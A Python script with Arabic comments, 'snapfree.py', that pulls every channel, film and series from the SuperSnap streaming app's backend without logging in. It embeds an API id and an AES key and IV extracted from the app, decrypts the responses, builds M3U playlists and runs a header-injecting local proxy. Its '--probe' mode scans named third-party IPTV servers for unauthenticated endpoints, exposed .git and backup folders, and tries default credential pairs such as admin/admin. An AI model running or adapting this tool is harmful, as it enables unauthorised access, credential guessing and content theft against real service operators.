#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
snapfree.py  v1.0
=========================================================
سحب كل قنوات / أفلام / مسلسلات تطبيق SuperSnap + عائلتنا TV
بدون تسجيل دخول نهائيًا (الباك-إند المفتوح).

- stdlib بس: يشتغل على Pydroid من غير pip install
- الـ AES-256-CBC مكتوب بايثون خالص جوّه الملف
- تحديث تلقائي (التوكنات بتنتهي) + تحقق من كل رابط + سيرفر محلي
  يحقن الهيدرز للمشغلات اللي مش بتقرا #EXTVLCOPT

أوامر سريعة على Pydroid:
    python snapfree.py                 # سحب + فحص + إخراج
    python snapfree.py --no-check      # سحب سريع بدون فحص
    python snapfree.py --serve         # سيرفر محلي على 8088
    python snapfree.py --watch 20      # تحديث تلقائي كل 20 دقيقة
    python snapfree.py --probe         # فحص سيرفرات التطبيق (الثغرات)
    python snapfree.py --diag          # تشخيص سريع
"""

import argparse
import base64
import gzip
import json
import os
import re
import socket
import ssl
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import zlib
from concurrent.futures import ThreadPoolExecutor

VERSION = "1.0"

# =========================================================
# 1) إعدادات المصدر (اللي طلعناه من فكّ الحزمتين)
# =========================================================
API_BASE = "https://4if16snmumghp0i4cj4f82c2uhsxh55ptay3rsk03zl9vznzwg.sa050.shop/api/v6.2"
API_ID = "c0fc0d759097ebae"                      # الهيدر الوحيد المطلوب — مفيش توكن ولا أكونت
AES_KEY = bytes.fromhex("4E5C6D1A8B3FE8137A3B9DF26A9C4DE195267B8E6F6C0B4E1C3AE1D27F2B4E6F")
AES_IV = bytes.fromhex("A9C21F8D7E6B4A9DB12E4F9D5C1A7B8E")
UA_BROWSER = ("Mozilla/5.0 (Android 15; Mobile; rv:145.0) Gecko/145.0 Firefox/145.0")

# سيرفرات تطبيق SuperSnap (بتتقرا من نفس مصدر التطبيق — للتحديث التلقائي)
VIP_JSON = "https://raw.githubusercontent.com/tvalabody/sanad/refs/heads/main/VIP.json"

SSLCTX = ssl.create_default_context()
SSLCTX.check_hostname = False
SSLCTX.verify_mode = ssl.CERT_NONE

LOCK = threading.Lock()
QUIET = False


def log(*a):
    if QUIET:
        return
    with LOCK:
        print(*a, file=sys.stderr, flush=True)


# =========================================================
# 2) AES-256-CBC (بايثون خالص)
# =========================================================
SBOX = bytes.fromhex(
    "637c777bf26b6fc53001672bfed7ab76ca82c97dfa5947f0add4a2af9ca472c0"
    "b7fd9326363ff7cc34a5e5f171d8311504c723c31896059a071280e2eb27b275"
    "09832c1a1b6e5aa0523bd6b329e32f8453d100ed20fcb15b6acbbe394a4c58cf"
    "d0efaafb434d338545f9027f503c9fa851a3408f929d38f5bcb6da2110fff3d2"
    "cd0c13ec5f974417c4a77e3d645d197360814fdc222a908846eeb814de5e0bdb"
    "e0323a0a4906245cc2d3ac629195e479e7c8376d8dd54ea96c56f4ea657aae08"
    "ba78252e1ca6b4c6e8dd741f4bbd8b8a703eb5664803f60e613557b986c11d9e"
    "e1f8981169d98e949b1e87e9ce5528df8ca1890dbfe6426841992d0fb054bb16"
)
INV_SBOX = bytes(256)
_tmp = bytearray(256)
for _i, _v in enumerate(SBOX):
    _tmp[_v] = _i
INV_SBOX = bytes(_tmp)
RCON = [0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1B, 0x36, 0x6C, 0xD8, 0xAB, 0x4D]


def _xtime(a):
    a <<= 1
    if a & 0x100:
        a ^= 0x11B
    return a & 0xFF


def _mul(a, b):
    r = 0
    for _ in range(8):
        if b & 1:
            r ^= a
        b >>= 1
        a = _xtime(a)
    return r


MUL9 = [_mul(i, 9) for i in range(256)]
MUL11 = [_mul(i, 11) for i in range(256)]
MUL13 = [_mul(i, 13) for i in range(256)]
MUL14 = [_mul(i, 14) for i in range(256)]


class AES:
    """AES block cipher (128/192/256) — decrypt + encrypt بالبلوك."""

    def __init__(self, key):
        nk = len(key) // 4
        if nk not in (4, 6, 8):
            raise ValueError("bad key size")
        self.nr = nk + 6
        self.w = [list(key[4 * i:4 * i + 4]) for i in range(nk)]
        for i in range(nk, 4 * (self.nr + 1)):
            t = list(self.w[i - 1])
            if i % nk == 0:
                t = t[1:] + t[:1]
                t = [SBOX[b] for b in t]
                t[0] ^= RCON[i // nk - 1]
            elif nk > 6 and i % nk == 4:
                t = [SBOX[b] for b in t]
            self.w.append([self.w[i - nk][j] ^ t[j] for j in range(4)])
        self.rk = [sum(self.w[4 * r:4 * r + 4], []) for r in range(self.nr + 1)]

    @staticmethod
    def _add(state, rk):
        for i in range(16):
            state[i] ^= rk[i]

    @staticmethod
    def _inv_shift(state):
        # state is column-major: s[r][c] = state[4*c+r]
        for r in range(1, 4):
            row = [state[4 * c + r] for c in range(4)]
            row = row[-r:] + row[:-r]
            for c in range(4):
                state[4 * c + r] = row[c]

    @staticmethod
    def _shift(state):
        for r in range(1, 4):
            row = [state[4 * c + r] for c in range(4)]
            row = row[r:] + row[:r]
            for c in range(4):
                state[4 * c + r] = row[c]

    def decrypt_block(self, block):
        s = list(block)
        self._add(s, self.rk[self.nr])
        for rnd in range(self.nr - 1, -1, -1):
            self._inv_shift(s)
            for i in range(16):
                s[i] = INV_SBOX[s[i]]
            self._add(s, self.rk[rnd])
            if rnd:
                for c in range(4):
                    a0, a1, a2, a3 = s[4 * c], s[4 * c + 1], s[4 * c + 2], s[4 * c + 3]
                    s[4 * c] = MUL14[a0] ^ MUL11[a1] ^ MUL13[a2] ^ MUL9[a3]
                    s[4 * c + 1] = MUL9[a0] ^ MUL14[a1] ^ MUL11[a2] ^ MUL13[a3]
                    s[4 * c + 2] = MUL13[a0] ^ MUL9[a1] ^ MUL14[a2] ^ MUL11[a3]
                    s[4 * c + 3] = MUL11[a0] ^ MUL13[a1] ^ MUL9[a2] ^ MUL14[a3]
        return bytes(s)

    def encrypt_block(self, block):
        s = list(block)
        self._add(s, self.rk[0])
        for rnd in range(1, self.nr + 1):
            for i in range(16):
                s[i] = SBOX[s[i]]
            self._shift(s)
            if rnd != self.nr:
                for c in range(4):
                    a0, a1, a2, a3 = s[4 * c], s[4 * c + 1], s[4 * c + 2], s[4 * c + 3]
                    s[4 * c] = _mul(a0, 2) ^ _mul(a1, 3) ^ a2 ^ a3
                    s[4 * c + 1] = a0 ^ _mul(a1, 2) ^ _mul(a2, 3) ^ a3
                    s[4 * c + 2] = a0 ^ a1 ^ _mul(a2, 2) ^ _mul(a3, 3)
                    s[4 * c + 3] = _mul(a0, 3) ^ a1 ^ a2 ^ _mul(a3, 2)
            self._add(s, self.rk[rnd])
        return bytes(s)


def aes_cbc_decrypt(key, iv, data, unpad=True):
    c = AES(key)
    out = bytearray()
    prev = iv
    for i in range(0, len(data) - (len(data) % 16), 16):
        blk = data[i:i + 16]
        dec = c.decrypt_block(blk)
        out += bytes(x ^ y for x, y in zip(dec, prev))
        prev = blk
    if unpad and out:
        p = out[-1]
        if 0 < p <= 16 and out[-p:] == bytes([p]) * p:
            out = out[:-p]
    return bytes(out)


# =========================================================
# 3) HTTP
# =========================================================
def http_get(url, headers=None, timeout=25, retries=2):
    h = {"User-Agent": UA_BROWSER, "Accept": "*/*", "Accept-Encoding": "gzip"}
    if headers:
        h.update(headers)
    last = None
    for attempt in range(retries + 1):
        try:
            req = urllib.request.Request(url, headers=h)
            with urllib.request.urlopen(req, timeout=timeout, context=SSLCTX) as r:
                raw = r.read()
                enc = (r.headers.get("Content-Encoding") or "").lower()
                if "gzip" in enc or (raw[:2] == b"\x1f\x8b"):
                    try:
                        raw = gzip.decompress(raw)
                    except Exception:
                        pass
                elif "deflate" in enc:
                    try:
                        raw = zlib.decompress(raw)
                    except Exception:
                        try:
                            raw = zlib.decompress(raw, -15)
                        except Exception:
                            pass
                return r.status, raw, dict(r.headers)
        except urllib.error.HTTPError as e:
            try:
                body = e.read()
            except Exception:
                body = b""
            return e.code, body, dict(e.headers or {})
        except Exception as ex:  # noqa
            last = ex
            if attempt < retries:
                time.sleep(0.6 * (attempt + 1))
    raise last if last else RuntimeError("request failed")


def decrypt_payload(raw):
    """يفك أي شكل رد: JSON عادي / base64+AES / AES خام."""
    if not raw:
        raise ValueError("empty body")
    head = raw.lstrip()[:1]
    if head in (b"{", b"["):
        return json.loads(raw.decode("utf-8", "replace"))
    txt = raw.decode("utf-8", "replace").strip()
    # base64 (مع احتمالية URL-safe)
    b64 = txt.strip('"').replace("\n", "").replace("\r", "")
    try:
        enc = base64.b64decode(b64 + "=" * (-len(b64) % 4))
    except Exception:
        enc = base64.urlsafe_b64decode(b64 + "=" * (-len(b64) % 4))
    for candidate in (enc, raw):
        try:
            dec = aes_cbc_decrypt(AES_KEY, AES_IV, candidate)
            s = dec.decode("utf-8", "replace").strip()
            if s[:1] in ("{", "["):
                return json.loads(s)
        except Exception:
            continue
    raise ValueError("cannot decrypt payload")


class Api:
    def __init__(self, base=API_BASE, api_id=API_ID):
        self.base = base.rstrip("/")
        self.headers = {
            "id": api_id,
            "user-agent": UA_BROWSER,
            "accept-encoding": "gzip",
        }

    def get(self, path, retries=2):
        url = self.base + path
        last = None
        for attempt in range(retries + 1):
            try:
                st, raw, hdrs = http_get(url, self.headers, timeout=25, retries=0)
                if st != 200:
                    raise RuntimeError("HTTP %s on %s" % (st, path))
                return decrypt_payload(raw)
            except Exception as ex:  # noqa
                last = ex
                if attempt < retries:
                    time.sleep(0.7 * (attempt + 1))
        raise last

    def main(self, page=1):
        return self.get("/main?page=%d" % page)


# =========================================================
# 4) الزحف: أقسام ← أقسام فرعية ← عناصر فيها source
# =========================================================
def cat_path(cat_id, page):
    return "/category/%s?page=%d" % (cat_id, page)


def _items_of(resp):
    d = resp.get("data") if isinstance(resp, dict) else None
    if isinstance(d, dict):
        return d.get("items") or [], d.get("pagination") or {}
    if isinstance(d, list):
        return d, {}
    return [], {}


def crawl(api, max_pages=0, workers=8, deadline=None, only=None, verbose=True):
    """يرجّع (items, stats). items = عناصر فيها source."""
    t0 = time.time()
    roots = []
    page = 1
    while True:
        resp = api.main(page)
        items, pg = _items_of(resp)
        roots += items
        pages = int(pg.get("pages") or 1)
        if page >= pages or (max_pages and page >= max_pages):
            break
        page += 1
    if verbose:
        log("  [+] أقسام رئيسية: %d" % len(roots))

    found = {}
    seen_items = set()
    stats = {"categories": 0, "pages": 0, "items": 0, "streams": 0}
    queue = [(c.get("id"), c.get("name") or "") for c in roots if c.get("id")]
    visited = set()
    depth = 0
    while queue and depth < 4:
        nxt = []
        chunk = []
        for cid, cname in queue:
            if cid in visited:
                continue
            visited.add(cid)
            chunk.append((cid, cname))
        if only:
            chunk = [c for c in chunk if str(c[0]) in [str(x) for x in only]]
        if not chunk:
            break

        def fetch(task):
            cid, cname = task
            out = []
            page = 1
            while True:
                if deadline and time.time() > deadline:
                    break
                try:
                    resp = api.get(cat_path(cid, page))
                except Exception:
                    break
                items, pg = _items_of(resp)
                stats["pages"] += 1
                for it in items:
                    it["_cat"] = cname
                    out.append(it)
                pages = int(pg.get("pages") or 1)
                if page >= pages or (max_pages and page >= max_pages):
                    break
                page += 1
            return out

        with ThreadPoolExecutor(max_workers=workers) as ex:
            results = list(ex.map(fetch, chunk))

        for (cid, cname), items in zip(chunk, results):
            stats["categories"] += 1
            for it in items:
                stats["items"] += 1
                iid = str(it.get("id") or "")
                if it.get("source"):
                    if iid and iid not in seen_items:
                        seen_items.add(iid)
                        found[iid] = it
                elif iid and iid not in visited:
                    nxt.append((iid, it.get("name") or cname))
        if verbose:
            log("  [+] مستوى %d: %d قسم | عناصر: %d | روابط: %d | %.0fs"
                % (depth + 1, len(chunk), stats["items"], len(found), time.time() - t0))
        queue = nxt
        depth += 1

    stats["streams"] = len(found)
    stats["seconds"] = round(time.time() - t0, 1)
    return list(found.values()), stats


# =========================================================
# 5) التصنيف والروابط
# =========================================================
LIVE_TYPES = {"live", "channel", "tv"}
VOD_TYPES = {"movie", "movies", "vod", "film"}
SERIES_TYPES = {"series", "episode", "episodes"}


def kind_of(item):
    t = (item.get("type") or "").lower()
    if t in LIVE_TYPES:
        return "live"
    if t in VOD_TYPES:
        return "vod"
    if t in SERIES_TYPES:
        return "series"
    src = item.get("source") or ""
    if "m3u8" in src or "redirect" in src:
        return "live"
    return "vod"


def clean_url(item):
    """يشيل بادئات التطبيق (413<F> / urlvplayer:// / A<->B) ويسيب http(s) صريح."""
    url = (item.get("source") or "").strip()
    if "<F>" in url:
        url = url.split("<F>")[-1].strip()
    if url.startswith("urlvplayer://"):
        url = url[len("urlvplayer://"):]
    m = re.search(r"https?://[^\s|<>\"]+", url)
    if m:
        url = m.group(0)
    return url


def clean_name(item):
    name = (item.get("name") or "بدون اسم").strip()
    name = re.sub(r"[\r\n\t]+", " ", name)
    return name[:120]


def build_m3u(items, kind=None, proxy=None):
    out = ["#EXTM3U"]
    n = 0
    for idx, it in enumerate(items):
        if kind and kind_of(it) != kind:
            continue
        url = clean_url(it)
        if not url:
            continue
        n += 1
        grp = (it.get("_cat") or ("بث مباشر" if kind_of(it) == "live" else "VOD")).strip()
        agent = (it.get("agent") or "").strip()
        out.append('#EXTINF:-1 tvg-id="%s" tvg-name="%s" group-title="%s",%s'
                   % (it.get("id", ""), clean_name(it), grp.replace('"', "'"), clean_name(it)))
        if agent:
            out.append("#EXTVLCOPT:http-user-agent=%s" % agent)
            out.append('#EXTHTTP:{"User-Agent":"%s"}' % agent.replace('"', "'"))
        if proxy:
            out.append(proxy(url, agent, it))
        else:
            out.append(url)
    if n == 0:
        return None
    return "\n".join(out) + "\n"


# =========================================================
# 6) الفحص الحقيقي (مانيفست + أول قطعة)
# =========================================================
def check_stream(item, timeout=12):
    """يرجّع (ok, reason, detail). ok=True يعني المانيفست رجع وفيه محتوى."""
    url = clean_url(item)
    if not url:
        return False, "no_url", ""
    h = {"User-Agent": (item.get("agent") or UA_BROWSER), "Accept": "*/*"}
    try:
        st, raw, hdrs = http_get(url, h, timeout=timeout, retries=0)
    except Exception as ex:  # noqa
        return False, "conn:%s" % type(ex).__name__, ""
    if st not in (200, 206):
        return False, "http:%s" % st, ""
    txt = raw[:4000].decode("utf-8", "replace")
    if "#EXTM3U" not in txt and not raw[:1] == b"\x47":  # TS sync byte
        if "<html" in txt.lower():
            return False, "html_page", ""
        return False, "not_manifest", txt[:80]
    if "#EXTM3U" in txt:
        # جرّب أول variant / first segment
        m = re.search(r"^(?!#)(\S+\.m3u8\S*|\S+\.ts\S*)$", txt, re.M)
        if m:
            child = m.group(1)
            if not child.startswith("http"):
                child = url.rsplit("/", 1)[0] + "/" + child
            try:
                st2, raw2, _ = http_get(child, h, timeout=timeout, retries=0)
                if st2 in (200, 206) and len(raw2) > 0:
                    return True, "ok", "%s bytes" % len(raw2)
                return False, "child:%s" % st2, ""
            except Exception as ex:  # noqa
                return False, "child_conn:%s" % type(ex).__name__, ""
    return True, "ok", ""


def check_all(items, workers=32, limit=0, verbose=True):
    subset = items[:limit] if limit else items
    ok, bad = [], {}
    t0 = time.time()
    done = 0

    def w(it):
        return it, check_stream(it)

    with ThreadPoolExecutor(max_workers=workers) as ex:
        for it, (good, reason, detail) in ex.map(w, subset):
            done += 1
            if good:
                ok.append(it)
            else:
                bad[reason] = bad.get(reason, 0) + 1
            if verbose and done % 100 == 0:
                log("  [=] فحص %d/%d — شغّال %d" % (done, len(subset), len(ok)))
    if verbose:
        log("  [+] الفحص خلص: %d/%d شغّال في %.0fs" % (len(ok), len(subset), time.time() - t0))
    return ok, bad


# =========================================================
# 7) سيرفر محلي يحقن الهيدرز ويعيد توليد البلاي-ليست
# =========================================================
def make_proxy_url_factory(host, port):
    def factory(url, agent, item):
        q = urllib.parse.urlencode({"u": url, "a": agent or ""})
        return "http://%s:%d/go?%s" % (host, port, q)
    return factory


def serve(api, host="0.0.0.0", port=8088, refresh=600, workers=32, limit=0):
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

    state = {"items": [], "ts": 0, "busy": False}

    def refresh_now():
        if state["busy"]:
            return
        state["busy"] = True
        try:
            log("[*] تحديث الكتالوج...")
            items, stats = crawl(api, workers=workers)
            if limit:
                items = items[:limit]
            state["items"] = items
            state["ts"] = time.time()
            log("[+] جاهز: %d رابط" % len(items))
        except Exception as ex:  # noqa
            log("[!] فشل التحديث: %s" % ex)
        finally:
            state["busy"] = False

    threading.Thread(target=refresh_now, daemon=True).start()

    class H(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, *a):
            pass

        def _send(self, code, body=b"", ctype="text/plain; charset=utf-8", extra=None):
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Access-Control-Allow-Origin", "*")
            for k, v in (extra or {}).items():
                self.send_header(k, v)
            self.end_headers()
            if body:
                self.wfile.write(body)

        def do_GET(self):
            parsed = urllib.parse.urlparse(self.path)
            qs = urllib.parse.parse_qs(parsed.query)
            if parsed.path in ("/", "/list.m3u", "/live.m3u", "/all.m3u"):
                if time.time() - state["ts"] > refresh:
                    threading.Thread(target=refresh_now, daemon=True).start()
                kind = None
                if parsed.path == "/live.m3u":
                    kind = "live"
                body = build_m3u(state["items"], kind=kind,
                                 proxy=make_proxy_url_factory(self.headers.get("Host", "127.0.0.1").split(":")[0], port))
                body = (body or "#EXTM3U\n").encode("utf-8")
                return self._send(200, body, "application/vnd.apple.mpegurl")
            if parsed.path == "/go":
                url = (qs.get("u") or [""])[0]
                agent = (qs.get("a") or [""])[0] or UA_BROWSER
                if not url.startswith("http"):
                    return self._send(400, b"bad url")
                try:
                    st, raw, hdrs = http_get(url, {"User-Agent": agent, "Accept": "*/*",
                                                   "Range": self.headers.get("Range", "")}, timeout=20, retries=0)
                except Exception as ex:  # noqa
                    return self._send(502, str(ex).encode())
                ctype = (hdrs.get("Content-Type") or "application/octet-stream")
                if "mpegurl" in ctype or raw[:7] == b"#EXTM3U":
                    txt = raw.decode("utf-8", "replace")
                    base = url.rsplit("/", 1)[0] + "/"

                    def rw(m):
                        line = m.group(0)
                        if line.startswith("#") or not line.strip():
                            return line
                        absolute = line if line.startswith("http") else base + line
                        return "/go?" + urllib.parse.urlencode({"u": absolute, "a": agent})

                    txt = "\n".join(rw(type("M", (), {"group": lambda s, i=None: l})()) if False else
                                   (l if l.startswith("#") or not l.strip()
                                    else "/go?" + urllib.parse.urlencode(
                                        {"u": (l if l.startswith("http") else base + l), "a": agent}))
                                   for l in txt.splitlines())
                    return self._send(200, txt.encode("utf-8"), "application/vnd.apple.mpegurl")
                return self._send(200 if st in (200, 206) else st, raw, ctype)

    log("[*] السيرفر المحلي شغّال:  http://<ip-جهازك>:%d/list.m3u" % port)
    log("    في VLC / TiviMate:  http://127.0.0.1:%d/list.m3u   (أو IP الموبايل لو نفس الشبكة)" % port)
    httpd = ThreadingHTTPServer((host, port), H)
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        log("تم الإيقاف.")


# =========================================================
# 8) فحص سيرفرات تطبيق SuperSnap (الثغرات / بدون تسجيل)
# =========================================================
XC_TESTS = [
    ("/player_api.php", "معلومات السيرفر بدون أكونت"),
    ("/player_api.php?username=&password=", "يوزر/باس فاضي"),
    ("/panel_api.php", "panel_api بدون توثيق"),
    ("/get.php?username=&password=&type=m3u_plus&output=ts", "بلاي-ليست بدون توثيق"),
    ("/api.php", "API إداري"),
    ("/xmltv.php", "EPG بدون توثيق"),
    ("/.git/config", "تسريب git"),
    ("/backups/", "مجلد نسخ احتياطية"),
    ("/tmp/", "مجلد مؤقت"),
]
WEAK_CREDS = [("test", "test"), ("demo", "demo"), ("trial", "trial"), ("guest", "guest"),
              ("admin", "admin"), ("0000", "0000"), ("1234", "1234"), ("line", "line")]


FALLBACK_SERVERS = [
    ("server_1", "http://amlive.cc:80"), ("server_2", "http://dana4kpro.com:8080"),
    ("server_3", "http://fun26.xyz"), ("server_4", "http://showplustv.info:80"),
    ("server_5", "http://iqli.online"), ("server_6", "http://baqiramlive.site"),
    ("server_7", "http://km-in.org"), ("server_8", "http://golden-pro-it.com:8080"),
    ("server_9", "http://freezone657.site:2052"), ("server_10", "http://marveliptv.life:80"),
    ("server_11", "http://myhand.org:8080"),
]


def _loose_json(txt):
    """ملف السيرفرات مش JSON سليم (بيبدأ بـ "dns_system": بدون أقواس)."""
    txt = txt.strip()
    for cand in (txt, "{" + txt + "}", "{" + txt.rstrip(",") + "}"):
        try:
            return json.loads(cand)
        except Exception:
            continue
    return None


def load_vip_servers():
    try:
        st, raw, _ = http_get(VIP_JSON, {"Accept": "application/json"}, timeout=15)
        j = _loose_json(raw.decode("utf-8", "replace"))
        out = []
        if isinstance(j, dict):
            sysd = j.get("dns_system") or {}
            for s in (sysd.get("servers") or []):
                if s.get("url"):
                    out.append((s.get("id") or s.get("name") or "srv", s["url"]))
        if out:
            return out
    except Exception as ex:  # noqa
        log("[!] مفيش نت لملف السيرفرات (%s) — هستخدم القائمة المدمجة" % ex)
    return list(FALLBACK_SERVERS)


def probe_servers(server_list=None, do_weak=True):
    servers = server_list or load_vip_servers()
    report = []
    for sid, base in servers:
        base = base.rstrip("/")
        rec = {"id": sid, "url": base, "findings": []}
        for path, label in XC_TESTS:
            try:
                st, raw, _ = http_get(base + path, {"User-Agent": "SuperSnap/1.0"}, timeout=10, retries=0)
            except Exception as ex:  # noqa
                rec["findings"].append((path, label, "0", type(ex).__name__))
                continue
            body = raw[:140].decode("utf-8", "replace").replace("\n", " ")
            rec["findings"].append((path, label, str(st), body))
        if do_weak:
            hits = []
            for u, p in WEAK_CREDS:
                try:
                    st, raw, _ = http_get(base + "/player_api.php?username=%s&password=%s" % (u, p),
                                          {"User-Agent": "SuperSnap/1.0"}, timeout=8, retries=0)
                    txt = raw.decode("utf-8", "replace")
                    if '"auth":1' in txt or '"auth": 1' in txt or '"auth":true' in txt:
                        hits.append((u, p))
                except Exception:
                    break
            rec["weak"] = hits
        report.append(rec)
        log("  [>] %s" % base)
    return report


def _printable(b, n=140):
    b = b[:n]
    if isinstance(b, bytes):
        b = b.decode("utf-8", "replace")
    out = "".join(ch if 32 <= ord(ch) < 127 or ch in "أإآبتثجحخدذرزسشصضطظعغفقكلمنهويىء " else " "
                  for ch in b)
    return " ".join(out.split())


def probe_report_text(report):
    L = ["تقرير فحص سيرفرات التطبيق (بدون تسجيل دخول) — %s" % time.strftime("%Y-%m-%d %H:%M"),
         "=" * 70, ""]
    open_hits = 0
    for rec in report:
        L.append("السيرفر: %s  (%s)" % (rec["url"], rec["id"]))
        for path, label, st, body in rec["findings"]:
            body = _printable(body)
            flag = ""
            low = body.lower()
            if st == "200" and body.startswith("{"):
                if ('"auth":1' in low or '"auth": 1' in low or '"items"' in low
                        or '"categories"' in low or '"live_streams"' in low):
                    flag = "  <== بيانات بدون توثيق !!"
                    open_hits += 1
                else:
                    flag = "  (رد بدون توثيق بس من غير بيانات — auth:0)"
            L.append("   %-56s %-4s %s%s" % (path, st, label, flag))
            if body:
                L.append("        ↳ %s" % body[:110])
        if rec.get("weak"):
            L.append("   [!] أكونتات ضعيفة شغّالة: %s" % rec["weak"])
        L.append("")
    L.append("الخلاصة: %d مسار رجّع بيانات فعلية بدون توثيق على %d سيرفر." % (open_hits, len(report)))
    L.append("سيرفرات Xtream Codes بتحتاج username/password صحيح — مفيش تجاوز توثيق مباشر.")
    return "\n".join(L)


# =========================================================
# 9) التشغيل
# =========================================================
def gather(api, args):
    deadline = time.time() + args.max_seconds if args.max_seconds else None
    return crawl(api, max_pages=args.max_pages, workers=args.threads,
                 deadline=deadline, only=args.only)


def dump(items, outdir, args, checked=False):
    live = [i for i in items if kind_of(i) == "live"]
    vod = [i for i in items if kind_of(i) in ("vod", "series")]
    files = {}
    for name, subset, kind in (("snapfree_live.m3u", live, "live"),
                               ("snapfree_vod.m3u", vod, None),
                               ("snapfree_all.m3u", items, None)):
        text = build_m3u(subset, kind=kind)
        if text:
            p = os.path.join(outdir, name)
            with open(p, "w", encoding="utf-8") as f:
                f.write(text)
            files[name] = len(text.splitlines()) // 2
    cat = []
    for it in items:
        cat.append({
            "id": it.get("id"), "name": it.get("name"), "type": kind_of(it),
            "group": it.get("_cat"), "image": it.get("image"),
            "url": clean_url(it), "agent": it.get("agent") or "",
        })
    with open(os.path.join(outdir, "snapfree_channels.json"), "w", encoding="utf-8") as f:
        json.dump(cat, f, ensure_ascii=False, indent=1)
    return files, live, vod


def main():
    global QUIET
    ap = argparse.ArgumentParser(description="snapfree — سحب القنوات بدون تسجيل دخول")
    ap.add_argument("--out", default=".", help="مجلد الإخراج")
    ap.add_argument("--threads", type=int, default=8)
    ap.add_argument("--max-pages", type=int, default=0, help="أقصى صفحات لكل قسم (0 = الكل)")
    ap.add_argument("--max-seconds", type=int, default=0, help="حد أقصى للزحف بالثواني")
    ap.add_argument("--only", default="", help="أرقام أقسام محددة: 1,18,34")
    ap.add_argument("--no-check", action="store_true", help="سحب بدون فحص الروابط")
    ap.add_argument("--check-limit", type=int, default=0)
    ap.add_argument("--serve", action="store_true")
    ap.add_argument("--port", type=int, default=8088)
    ap.add_argument("--refresh", type=int, default=600)
    ap.add_argument("--watch", type=int, default=0, help="تحديث تلقائي كل N دقيقة")
    ap.add_argument("--probe", action="store_true", help="فحص سيرفرات التطبيق")
    ap.add_argument("--diag", action="store_true")
    ap.add_argument("--quiet", action="store_true")
    args = ap.parse_args()
    QUIET = args.quiet
    os.makedirs(args.out, exist_ok=True)
    api = Api()
    args.only = [x for x in args.only.split(",") if x.strip()] if args.only else []

    if args.diag:
        print("snapfree v%s — تشخيص" % VERSION)
        try:
            j = api.main(1)
            items, pg = _items_of(j)
            print("  [ok] الهوست شغّال | أقسام رئيسية: %d | pagination: %s" % (len(items), pg))
            if items:
                cid = items[0]["id"]
                r = api.get(cat_path(cid, 1))
                it2, pg2 = _items_of(r)
                print("  [ok] قسم تجريبي %s: %d عنصر" % (cid, len(it2)))
                for x in it2[:3]:
                    print("      - %s | %s" % (x.get("name"), (x.get("source") or "")[:80]))
        except Exception as ex:  # noqa
            print("  [!] فشل: %s: %s" % (type(ex).__name__, ex))
            return 2
        return 0

    if args.probe:
        rep = probe_servers()
        txt = probe_report_text(rep)
        p = os.path.join(args.out, "snap_probe_report.txt")
        with open(p, "w", encoding="utf-8") as f:
            f.write(txt)
        print(txt)
        print("\nمحفوظ في: %s" % p)
        return 0

    if args.serve:
        return serve(api, port=args.port, refresh=args.refresh, workers=args.threads,
                     limit=args.check_limit)

    while True:
        log("=" * 58)
        log(" snapfree v%s — سحب بدون تسجيل دخول" % VERSION)
        log("=" * 58)
        items, stats = gather(api, args)
        log("[+] اتسحب: %d عنصر | روابط: %d | %.0fs"
            % (stats["items"], stats["streams"], stats["seconds"]))
        if not args.no_check and items:
            ok, bad = check_all(items, workers=max(16, args.threads * 4), limit=args.check_limit)
            report = {
                "total": len(items), "checked": len(ok) + sum(bad.values()),
                "working": len(ok), "failures": bad,
                "stats": stats, "time": time.strftime("%Y-%m-%d %H:%M"),
            }
            with open(os.path.join(args.out, "snapfree_report.json"), "w", encoding="utf-8") as f:
                json.dump(report, f, ensure_ascii=False, indent=1)
            items = ok
        files, live, vod = dump(items, args.out, args, checked=not args.no_check)
        log("[+] الملفات:")
        for k, v in files.items():
            log("    %-22s %d رابط" % (k, v))
        log("    %-22s %d عنصر" % ("snapfree_channels.json", len(items)))
        if not args.watch:
            break
        log("[*] تحديث تلقائي بعد %d دقيقة (Ctrl+C للإيقاف)" % args.watch)
        time.sleep(args.watch * 60)
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\nتم الإيقاف.")
